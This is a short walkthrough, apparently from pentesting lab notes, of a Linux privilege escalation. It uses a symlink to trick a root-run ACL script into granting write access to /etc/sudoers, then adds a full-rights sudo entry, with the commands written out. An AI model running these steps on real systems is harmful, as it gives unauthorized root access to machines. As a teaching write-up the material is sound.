---
icon: terminal
---

# Sudo ACL / symbolic link - Linux Privilege Escalation

By running the `sudo -l` command, we discover that we can run a script as **root**.

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/image (2252).png" alt=""><figcaption></figcaption></figure>

This Bash script modifies user access permissions on a specific file using ACLs, after checking the path validity and the target is a file.

<figure><img src="../../.gitbook/assets/image (2246).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2247).png" alt=""><figcaption></figcaption></figure>

Finally, let's grant the mtz user the read and write rights on the file

```bash
sudo /opt/acl.sh mtz rw /etc/sudoers
```

An error occurs because the file must be located in our `/home/mtz` directory

<figure><img src="../../.gitbook/assets/image (2248).png" alt="" width="535"><figcaption></figcaption></figure>

To resolve a bypass solution could be to create a symbolic link from a system file to the `/home/mtz/` directory and run the script on that link.

```bash
ln -s /etc/sudoers /home/mtz/sudoers_link
sudo /opt/acl.sh mtz rw /home/mtz/sudoers_link
```

<figure><img src="../../.gitbook/assets/image (2249).png" alt=""><figcaption></figcaption></figure>

We need to modify the file "suders\ link", which will update the sudoers file, to give all rights to the mtz user.

```bash
mtz ALL=(ALL:ALL) ALL
```

<figure><img src="../../.gitbook/assets/image (2250).png" alt=""><figcaption></figcaption></figure>
